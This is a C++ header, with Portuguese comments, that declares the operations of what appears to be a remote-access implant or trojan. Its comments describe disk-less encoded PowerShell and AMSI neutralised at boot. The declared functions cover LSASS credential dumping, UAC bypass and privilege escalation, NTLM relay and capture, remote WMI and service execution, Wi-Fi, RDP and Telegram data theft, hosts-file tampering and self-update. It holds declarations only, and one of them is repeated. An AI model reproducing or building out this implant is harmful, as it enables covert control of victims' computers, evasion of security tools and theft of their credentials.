// language: C++, file: remote_ops.h
// Operacoes remotas de alto nivel. Cada funcao devolve JSON pronto para o
// servidor (mesmo formato que o painel ja consome).

#ifndef REMOTE_OPS_H
#define REMOTE_OPS_H

#include <string>

// Shell cmd e PowerShell. PowerShell vai por -EncodedCommand: nenhum script
// toca o disco e o AMSI ja foi neutralizado no boot.
std::string op_shell(const std::string& command, int timeout_ms);
std::string op_shell_raw(const std::string& command, int timeout_ms);
std::string op_powershell(const std::string& script, int timeout_ms);

// Processos
std::string op_process_list();
std::string op_process_kill(unsigned long pid);
std::string op_process_suspend(unsigned long pid, bool suspend);
std::string op_process_priority(unsigned long pid, unsigned long priority);

// Registro
std::string op_registry(const std::string& action, const std::string& path,
                        const std::string& name, const std::string& value);

// Elevacao
std::string op_uac(const std::string& method, const std::string& command);

// Interacao com a sessao do alvo
std::string op_msgbox(const std::string& texto, const std::string& titulo);
std::string op_clip_set(const std::string& texto);
std::string op_open_url(const std::string& url);
std::string op_wallpaper(const std::string& caminho);
std::string op_play_sound(const std::string& caminho);
std::string op_power(const std::string& acao);
std::string op_monitor_off();
std::string op_hosts(const std::string& ip, const std::string& host, bool remover);
std::string op_telegram();

// Credenciais
std::string op_lsass_dump(const std::string& out_path);

// Ciclo de vida
std::string op_self_update(const std::string& url);
// Chave (token do assinante) para verificar X-2p-Sig do /x no update.
void ops_set_update_key(const std::string& token);
std::string op_uninstall();
std::string op_http_relay_keep(int escuta, const std::string& alvo_host, int alvo_porta, int timeout_ms);
std::string op_tcp_relay(int escuta, const std::string& alvo_host, int alvo_porta, int timeout_ms);
std::string op_ntlm_relay(int escuta, const std::string& alvo_host, int alvo_porta, int timeout_ms);
std::string op_http_relay_keep(int escuta, const std::string& alvo_host, int alvo_porta, int timeout_ms);
std::string op_ntlm_server(int porta, int timeout_ms);
std::string op_ntlm_capture(int porta, int timeout_ms);
std::string op_net_shares();
std::string op_net_users();
std::string op_wmi_exec(const std::string& host, const std::string& command);
std::string op_svc_remote(const std::string& host, const std::string& nome, const std::string& binario);
std::string op_smb_copy(const std::string& origem, const std::string& destino);
std::string op_wifi_dump();
std::string op_rdp_history();
std::string op_priv_list();
std::string op_priv_enable(const std::string& nome);
std::string op_token_run(unsigned long pid, const std::string& command);
// Orquestrador de elevacao: enumera vetores (token, spooler, uac_admin,
// servico, always_install_elevated) e executa os que dao prova local.
std::string op_elevate();

// Utilitario: habilita um privilegio no token atual (SeDebugPrivilege etc).
bool enable_privilege(const wchar_t* name);

#endif
